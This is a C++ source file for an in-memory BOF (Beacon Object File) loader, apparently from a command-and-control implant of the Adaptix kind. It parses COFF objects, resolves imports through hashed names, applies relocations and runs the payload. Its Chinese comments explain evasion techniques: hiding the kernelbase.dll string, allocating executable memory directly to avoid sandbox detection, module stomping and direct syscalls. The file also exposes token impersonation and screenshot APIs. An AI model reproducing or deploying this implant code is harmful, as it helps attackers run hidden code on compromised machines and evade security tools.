#include "bof_loader.h"
#include "ProcLoader.h"
#include "utils.h"
#include "Stomper.h"
#include "Boffer.h"
#include "Syscalls.h"

#define llabs(n) ((n) < 0 ? -(n) : (n))

#if defined(__x86_64__) || defined(_WIN64)
int IMP_LENGTH = 6;
#else
int IMP_LENGTH = 7;
#endif

int my_strncpy_s(char* dest, unsigned int destsz, const char* src, unsigned int count) {
	if (!dest || !src) return 1;
	if (destsz == 0)   return 2;

	unsigned int i = 0;
	for (; i < count && i < destsz - 1 && src[i] != '\0'; ++i)
		dest[i] = src[i];

	if (i < count && src[i] != '\0') {
		dest[0] = '\0';
		return 3;
	}
	dest[i] = '\0';
	return 0;
}

void InitBofOutputData()
{
	if (bofOutputPacker == NULL)
		bofOutputPacker = new Packer();
}

#define BEACON_FUNCTIONS_COUNT 32

BOF_API BeaconFunctions[BEACON_FUNCTIONS_COUNT] = {

	/// 5 - Data Parser API

	{ HASH_FUNC_BEACONDATAPARSE,              (LPVOID) BeaconDataParse },
	{ HASH_FUNC_BEACONDATAINT,                (LPVOID) BeaconDataInt },
	{ HASH_FUNC_BEACONDATASHORT,              (LPVOID) BeaconDataShort },
	{ HASH_FUNC_BEACONDATALENGTH,             (LPVOID) BeaconDataLength },
	{ HASH_FUNC_BEACONDATAEXTRACT,            (LPVOID) BeaconDataExtract },

	/// 2 - Output API

	{ HASH_FUNC_BEACONOUTPUT,                 (LPVOID) BeaconOutput },
	{ HASH_FUNC_BEACONPRINTF,                 (LPVOID) BeaconPrintf },

	/// 7 - Format API

	{ HASH_FUNC_BEACONFORMATALLOC,            (LPVOID) BeaconFormatAlloc },
	{ HASH_FUNC_BEACONFORMATRESET,            (LPVOID) BeaconFormatReset },
	{ HASH_FUNC_BEACONFORMATAPPEND,           (LPVOID) BeaconFormatAppend },
	{ HASH_FUNC_BEACONFORMATPRINTF,           (LPVOID) BeaconFormatPrintf },
	{ HASH_FUNC_BEACONFORMATTOSTRING,         (LPVOID) BeaconFormatToString },
	{ HASH_FUNC_BEACONFORMATFREE,             (LPVOID) BeaconFormatFree },
	{ HASH_FUNC_BEACONFORMATINT,              (LPVOID) BeaconFormatInt },

	/// 7 - Internal APIs

	{ HASH_FUNC_BEACONUSETOKEN,               (LPVOID) BeaconUseToken },
	{ HASH_FUNC_BEACONREVERTTOKEN,            (LPVOID) BeaconRevertToken },
	{ HASH_FUNC_BEACONISADMIN,                (LPVOID) BeaconIsAdmin },
	//{ HASH_FUNC_BEACONGETSPAWNTO,             BeaconGetSpawnTo },
	//{ HASH_FUNC_BEACONSPAWNTEMPORARYPROCESS,  BeaconSpawnTemporaryProcess },
	//{ HASH_FUNC_BEACONINJECTPROCESS,          BeaconInjectProcess },
	//{ HASH_FUNC_BEACONINJECTTEMPORARYPROCESS, BeaconInjectTemporaryProcess },
	//{ HASH_FUNC_BEACONCLEANUPPROCESS,         BeaconCleanupProcess },
	//{ HASH_FUNC_BEACONINFORMATION,            BeaconInformation },
	{ HASH_FUNC_TOWIDECHAR,					  (LPVOID) toWideChar },
	{ HASH_FUNC_BEACONADDVALUE,               (LPVOID) BeaconAddValue },
	{ HASH_FUNC_BEACONGETVALUE,               (LPVOID) BeaconGetValue },
	{ HASH_FUNC_BEACONREMOVEVALUE,            (LPVOID) BeaconRemoveValue },

	/// 2 - Adaptix APIs
	{ HASH_FUNC_AXADDSCREENSHOT,  (LPVOID) AxAddScreenshot },
	{ HASH_FUNC_AXDOWNLOADMEMORY, (LPVOID) AxDownloadMemory },

	/// 3 - Async BOF APIs
	{ HASH_FUNC_BEACONREGISTERTHREADCALLBACK,   (LPVOID) BeaconRegisterThreadCallback },
	{ HASH_FUNC_BEACONUNREGISTERTHREADCALLBACK, (LPVOID) BeaconUnregisterThreadCallback },
	{ HASH_FUNC_BEACONWAKEUP,                   (LPVOID) BeaconWakeup },
	{ HASH_FUNC_BEACONGETSTOPJOBEVENT,          (LPVOID) BeaconGetStopJobEvent },

	/// 5 - Other APIs

	{ HASH_FUNC_LOADLIBRARYA,                 (LPVOID) proxy_LoadLibraryA },
	{ HASH_FUNC_GETMODULEHANDLEA,             (LPVOID) proxy_GetModuleHandleA },
	{ HASH_FUNC_FREELIBRARY,                  (LPVOID) proxy_FreeLibrary },
	{ HASH_FUNC_GETPROCADDRESS,				  (LPVOID) proxy_GetProcAddress },
	{ HASH_FUNC___C_SPECIFIC_HANDLER,         NULL }, // GetProcAddress(kern, "__C_specific_handler");
};

void* FindProcBySymbol(char* symbol)
{
	if ( StrLenA(symbol) > IMP_LENGTH) {
		ULONG funcHash = Djb2A((PUCHAR) symbol + IMP_LENGTH);
		for (int i = 0; i < BEACON_FUNCTIONS_COUNT; i++) {
			if (funcHash == BeaconFunctions[i].hash) {
				if ( BeaconFunctions[i].proc != NULL ) 
					return BeaconFunctions[i].proc;
			}
		}

		char symbolCopy[1024] = { 0 };
		memcpy(symbolCopy, symbol, StrLenA(symbol));

		CHAR c1[] = { '$',0 };
		CHAR c2[] = { '@',0 };

		char* moduleName = symbolCopy + IMP_LENGTH;
		moduleName = StrTokA(moduleName, c1);

		char* funcName = StrTokA(NULL, c1);
		funcName = StrTokA(funcName, c2);

		funcHash = Djb2A((PUCHAR)funcName);
		HMODULE hModule = ApiWin->LoadLibraryA(moduleName);

		/* 先按 djb2 哈希在导出表里找（快、无字符串比较）；找不到时再用 GetProcAddress
		   兜底 —— 转发导出（kernel32 → kernelbase）等情况下哈希路径会失手，
		   没有这个兜底，BOF 的 $ 导入会随机解析失败并报 BOF_ERROR_SYMBOL。 */
		LPVOID resolved = NULL;
		if (hModule) {
			resolved = GetSymbolAddress(hModule, funcHash);
			if (!resolved && funcName)
				resolved = (LPVOID)ApiWin->GetProcAddress(hModule, funcName);
		}

		/* 跨模块兜底：Win7+ 里大量 API 的名字只存在于 kernelbase（kernel32 只保留
		   一部分转发名）。BOF 生态里习惯写 KERNEL32$Xxx，不兜底就会直接报
		   BOF_ERROR_SYMBOL。这里依次试 kernelbase / kernel32 / advapi32 / ntdll。 */
		if (!resolved && funcName) {
			static HMODULE s_kernelbase = NULL;
			if (!s_kernelbase) {
				/* 特征：不落 "kernelbase.dll" 明文，逐字符用 HdChrA 编码后再还原 */
				char kbName[15];
				kbName[0]  = HdChrA('k'); kbName[1]  = HdChrA('e'); kbName[2]  = HdChrA('r');
				kbName[3]  = HdChrA('n'); kbName[4]  = HdChrA('e'); kbName[5]  = HdChrA('l');
				kbName[6]  = HdChrA('b'); kbName[7]  = HdChrA('a'); kbName[8]  = HdChrA('s');
				kbName[9]  = HdChrA('e'); kbName[10] = HdChrA('.'); kbName[11] = HdChrA('d');
				kbName[12] = HdChrA('l'); kbName[13] = HdChrA('l'); kbName[14] = 0;
				for (int i = 0; i < 14; i++)
					kbName[i] = HdChrA(kbName[i]);
				s_kernelbase = ApiWin->LoadLibraryA(kbName);
			}

			HMODULE mods[4];
			int modCount = 0;
			if (s_kernelbase)              mods[modCount++] = s_kernelbase;
			if (SysModules && SysModules->Kernel32) mods[modCount++] = SysModules->Kernel32;
			if (SysModules && SysModules->Advapi32) mods[modCount++] = SysModules->Advapi32;
			if (SysModules && SysModules->Ntdll)    mods[modCount++] = SysModules->Ntdll;

			for (int i = 0; i < modCount && !resolved; i++) {
				if (mods[i] == hModule)
					continue;
				resolved = (LPVOID)ApiWin->GetProcAddress(mods[i], funcName);
				if (!resolved)
					resolved = GetSymbolAddress(mods[i], funcHash);
			}
		}

		memset(symbolCopy, 0, StrLenA(symbol));

		if (resolved)
			return resolved;
	}

	return NULL;
}

char* PrepareEntryName(char* targetFuncName)
{
#if defined(__x86_64__) || defined(_WIN64)
	return targetFuncName;
#else
	int targetLength = StrLenA(targetFuncName);
	char* entryName = (char*)MemAllocLocal(targetLength + 2);
	if (!entryName)
		return NULL;

	entryName[0] = '_';
	memcpy(entryName + 1, targetFuncName, targetLength + 1);
	return entryName;
#endif
}

void FreeFunctionName(char* targetFuncName)
{
#if !defined(__x86_64__) && !defined(_WIN64)
	MemFreeLocal((LPVOID*) & targetFuncName, StrLenA(targetFuncName));
#endif
}

bool AllocateSections(unsigned char* coffFile, COF_HEADER* pHeader, PCHAR* mapSections)
{
	for (int i = 0; i < pHeader->NumberOfSections; i++) {
		COF_SECTION* pSection = (COF_SECTION*)(coffFile + sizeof(COF_HEADER) + (sizeof(COF_SECTION) * i));
		/* 一次性按目标权限分配，之后不再调用 NtProtectVirtualMemory：
		   "RW -> RX 变更"（把非镜像内存改成可执行）比"直接申请可执行内存"更容易被沙箱判为
		   运行时代码生成/载荷解密。数据段保持 RW（不需要执行权限）。 */
		DWORD prot = (pSection->Characteristics & IMAGE_SCN_MEM_EXECUTE) ? PAGE_EXECUTE_READWRITE : PAGE_READWRITE;

		/* 可执行段优先从"被踩踏的合法模块"的 .text 里切（仅 USE_MODULE_STOMPING 生效），
		   切不到再退回私有 VirtualAlloc —— 行为不变，只是内存归属更像正常程序。 */
		mapSections[i] = NULL;
#ifdef STOMP_BOF
		/* 注意：COFF 里有指向 kernel32/kernelbase 的 REL32 重定位，
		   而踩踏模块（如 mfreadwrite @0x7ff8...）与 kernel32(@0x7ffd...) 相距 >4GB，
		   直接把 BOF 段放进踩踏区会让 REL32 越界（实测：bof: rel32 out of range）。
		   所以默认不用踩踏区承载 BOF；需要时加 -DSTOMP_BOF 自行承担这个限制。 */
		if (pSection->Characteristics & IMAGE_SCN_MEM_EXECUTE)
			mapSections[i] = (char*)StompAlloc(pSection->SizeOfRawData);
#endif
		if (!mapSections[i])
			mapSections[i] = (char*)ApiWin->VirtualAlloc(NULL, pSection->SizeOfRawData, MEM_COMMIT | MEM_RESERVE, prot);
		if (!mapSections[i] && pSection->SizeOfRawData)
			return FALSE;
		
		if (pSection->PointerToRawData)
			memcpy(mapSections[i], coffFile + pSection->PointerToRawData, pSection->SizeOfRawData);
		else 
			memset(mapSections[i], 0, pSection->SizeOfRawData);
	}
	return TRUE;
}

void CleanupSections(PCHAR* mapSections, int maxSections)
{
	for (int i = 0; i < maxSections; i++) {
		if (mapSections[i]) {
			SIZE_T sz = 0;
			NtFreeVirtualMemory_SYSCALL(NtCurrentProcess(), (PVOID*)&mapSections[i], &sz, MEM_RELEASE);
			mapSections[i] = NULL;
		}
	}
}

bool ProcessRelocations(unsigned char* coffFile, COF_HEADER* pHeader, PCHAR* mapSections, COF_SYMBOL* pSymbolTable, LPVOID* mapFunctions)
{
	bool status = TRUE;
	int mapFunctionsSize = 0;
	char* procSymbol = NULL;
	char  procSymbolShort[9] = { 0 };

	for (int sectionIndex = 0; sectionIndex < pHeader->NumberOfSections; sectionIndex++) {
		COF_SECTION* pSection = (COF_SECTION*)(coffFile + sizeof(COF_HEADER) + (sizeof(COF_SECTION) * sectionIndex));
		COF_RELOCATION* pRelocTable = (COF_RELOCATION*)(coffFile + pSection->PointerToRelocations);

		for (int relocIndex = 0; relocIndex < pSection->NumberOfRelocations; relocIndex++) {
			COF_SYMBOL pSymbol = pSymbolTable[pRelocTable->SymbolTableIndex];
			if (pRelocTable->SymbolTableIndex >= pHeader->NumberOfSymbols) {
				BeaconOutput(BOF_ERROR_PARSE, NULL, 0);
				return FALSE;
			}

			int offset = 0;
			void* procAddress = NULL;
#ifdef _WIN64
			unsigned long long bigOffset = 0;
#endif

			if (pSymbol.Name.dwName[0] == 0) {
				procSymbol = ((char*)(pSymbolTable + pHeader->NumberOfSymbols)) + pSymbol.Name.dwName[1];
			}
			else {
				if (pSymbol.Name.cName[7] != 0) {
					my_strncpy_s(procSymbolShort, sizeof(procSymbolShort), pSymbol.Name.cName, sizeof(pSymbol.Name.cName));
					procSymbol = procSymbolShort;
				}
				else {
					procSymbol = pSymbol.Name.cName;
				}
			}

			if (pSymbol.SectionNumber > 0)  {
				procAddress = mapSections[pSymbol.SectionNumber - 1];
				procAddress = (void*)((char*)procAddress + pSymbol.Value);
			}
			else if(pSymbol.Value == 0 && (pSymbol.StorageClass == IMAGE_SYM_CLASS_EXTERNAL || pSymbol.StorageClass == IMAGE_SYM_CLASS_EXTERNAL_DEF)) {
				procAddress = FindProcBySymbol(procSymbol);
				if (procAddress == NULL && pSymbolTable[pRelocTable->SymbolTableIndex].SectionNumber == 0) {
					BeaconOutput(BOF_ERROR_SYMBOL, procSymbol, StrLenA(procSymbol));
					status = FALSE;
				}
				else {
					mapFunctions[mapFunctionsSize] = procAddress;
					procAddress = &mapFunctions[mapFunctionsSize];
					mapFunctionsSize++;
				}
			}
			else  {
				BeaconOutput(BOF_ERROR_SYMBOL, "Undefined symbol", 17);
				status = FALSE;
			}

			if (status != FALSE) {
#ifdef _WIN64
				if (pRelocTable->Type == IMAGE_REL_AMD64_ADDR64) // Type == 1 - 64-bit VA of the relocation target
				{
					memcpy(&bigOffset, mapSections[sectionIndex] + pRelocTable->VirtualAddress, sizeof(unsigned long long));
					bigOffset += (unsigned long long) procAddress;
					memcpy(mapSections[sectionIndex] + pRelocTable->VirtualAddress, &bigOffset, sizeof(unsigned long long));
				}
				else if (pRelocTable->Type == IMAGE_REL_AMD64_ADDR32NB) // Type == 3 relocation code
				{
					memcpy(&offset, mapSections[sectionIndex] + pRelocTable->VirtualAddress, sizeof(int));
					if (((char*)(mapSections[pSymbol.SectionNumber - 1] + offset) - (char*)(mapSections[sectionIndex] + pRelocTable->VirtualAddress + 4)) > 0xffffffff) {
						return FALSE;
					}
					offset = ((char*)(mapSections[pSymbol.SectionNumber - 1] + offset) - (char*)(mapSections[sectionIndex] + pRelocTable->VirtualAddress + 4));
					offset += pSymbolTable[pRelocTable->SymbolTableIndex].Value;
					memcpy(mapSections[sectionIndex] + pRelocTable->VirtualAddress, &offset, sizeof(int));
				}
				// Type == 4,5,6,7,8,9 relocation code (make global variables)
				else if (pRelocTable->Type == IMAGE_REL_AMD64_REL32 || pRelocTable->Type == IMAGE_REL_AMD64_REL32_1 || pRelocTable->Type == IMAGE_REL_AMD64_REL32_2 || pRelocTable->Type == IMAGE_REL_AMD64_REL32_3 || pRelocTable->Type == IMAGE_REL_AMD64_REL32_4 || pRelocTable->Type == IMAGE_REL_AMD64_REL32_5)
				{
					offset = 0;
					int typeIndex = pRelocTable->Type - 4;

					memcpy(&offset, mapSections[sectionIndex] + pRelocTable->VirtualAddress, sizeof(int));
					if (llabs((long long)procAddress - (long long)(mapSections[sectionIndex] + pRelocTable->VirtualAddress + 4 + typeIndex)) > UINT_MAX) {
						/* 32 位位移装不下：说明段和导入表被分配到了相距 >4GB 的位置
						   （历史原因：段用了 MEM_TOP_DOWN）。给出可见的错误，而不是静默失败。 */
						BeaconPrintf(CALLBACK_ERROR, "bof: rel32 out of range (section and mapFunctions too far apart)\n");
						return FALSE;
					}
					offset += ((size_t)procAddress - ((size_t)mapSections[sectionIndex] + pRelocTable->VirtualAddress + 4 + typeIndex));
					memcpy(mapSections[sectionIndex] + pRelocTable->VirtualAddress, &offset, sizeof(int));
				}
#else
				if (pRelocTable->Type == IMAGE_REL_I386_DIR32)
				{
					offset = 0;
					memcpy(&offset, mapSections[sectionIndex] + pRelocTable->VirtualAddress, sizeof(int));
					offset = (unsigned int)procAddress + offset;
					memcpy(mapSections[sectionIndex] + pRelocTable->VirtualAddress, &offset, sizeof(unsigned int));
				}
				else if (pRelocTable->Type == IMAGE_REL_I386_REL32)
				{
					offset = 0;
					memcpy(&offset, mapSections[sectionIndex] + pRelocTable->VirtualAddress, sizeof(int));
					offset = (unsigned int)procAddress - (unsigned int)(mapSections[sectionIndex] + pRelocTable->VirtualAddress + 4);
					memcpy(mapSections[sectionIndex] + pRelocTable->VirtualAddress, &offset, sizeof(unsigned int));
				}
#endif
			}
			pRelocTable = (COF_RELOCATION*)((char*)pRelocTable + sizeof(COF_RELOCATION));
		}
	}
	return status;
}

void ExecuteProc(char* entryFuncName, unsigned char* args, int argsSize, COF_SYMBOL* pSymbolTable, COF_HEADER* pHeader, PCHAR* mapSections)
{
	for (int i = 0; i < pHeader->NumberOfSymbols; i++) {
		if (StrCmpA(pSymbolTable[i].Name.cName, entryFuncName) == 0) {
			void(*proc)(char*, unsigned long) = (void(*)(char*, unsigned long)) (mapSections[pSymbolTable[i].SectionNumber - 1] + pSymbolTable[i].Value);
			proc((char*)args, argsSize);
			return;
		}
	}
	BeaconOutput(BOF_ERROR_ENTRY, NULL, 0);
}

Packer* ObjectExecute(ULONG taskId, char* targetFuncName, unsigned char* coffFile, unsigned int cofFileSize, unsigned char* args, int argsSize)
{
	COF_HEADER* pHeader      = NULL;
	COF_SYMBOL* pSymbolTable = NULL;
	PCHAR entryFuncName      = NULL;
	LPVOID* mapFunctions       = NULL;
	BOOL  result			 = FALSE;
	PCHAR mapSections[MAX_SECTIONS] = { 0 };
	SIZE_T szMf = 0;

	InitBofOutputData();
	bofTaskId = taskId;

	if (!coffFile || !targetFuncName) {
		goto RET;
	}

	pHeader = (COF_HEADER*)coffFile;
	pSymbolTable = (COF_SYMBOL*)(coffFile + pHeader->PointerToSymbolTable);

	entryFuncName = PrepareEntryName(targetFuncName);
	if (!entryFuncName) {
		BeaconOutput(BOF_ERROR_ENTRY, NULL, 0);
		goto RET;
	}

	result = AllocateSections(coffFile, pHeader, mapSections);
	if (!result) {
		BeaconOutput(BOF_ERROR_ALLOC, NULL, 0);
		goto RET;
	}

	szMf = MAP_FUNCTIONS_SIZE;
	mapFunctions = NULL;

	/* 开了 module stomping 时，导入函数表必须和踩踏段同域分配：
	   否则两边相距 >4GB，所有 REL32 重定位都会越界（会打印 rel32 out of range）。 */
#ifdef STOMP_BOF
	mapFunctions = (LPVOID*)StompAlloc(MAP_FUNCTIONS_SIZE);
#endif
	if (!mapFunctions)
		NtAllocateVirtualMemory_SYSCALL(NtCurrentProcess(), (PVOID*)&mapFunctions, 0, &szMf, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
	if (!mapFunctions) {
		BeaconOutput(BOF_ERROR_ALLOC, NULL, 0);
		goto RET;
	}

	/* Relocations WRITE the resolved import pointers into mapFunctions, so the region
	   must stay writable until ProcessRelocations() is done. It used to be flipped to
	   PAGE_EXECUTE_READ right here, which made every BOF with imports fault on the first
	   `mapFunctions[i] = procAddress` and kill the agent thread. Re-protect afterwards. */
	result = ProcessRelocations(coffFile, pHeader, mapSections, pSymbolTable, mapFunctions);
	if (!result) {

		goto RET;
	}

	/* mapFunctions 是纯数据表，分配时就是 RW，无需任何保护属性变更 */


	ExecuteProc(entryFuncName, args, argsSize, pSymbolTable, pHeader, mapSections);

RET:
	if (mapFunctions) {
		SIZE_T sz = 0;
		NtFreeVirtualMemory_SYSCALL(NtCurrentProcess(), (PVOID*)&mapFunctions, &sz, MEM_RELEASE);
		mapFunctions = NULL;
	}

	FreeFunctionName(entryFuncName);
	CleanupSections(mapSections, MAX_SECTIONS);
	
	bofTaskId = 0;

	return bofOutputPacker;
}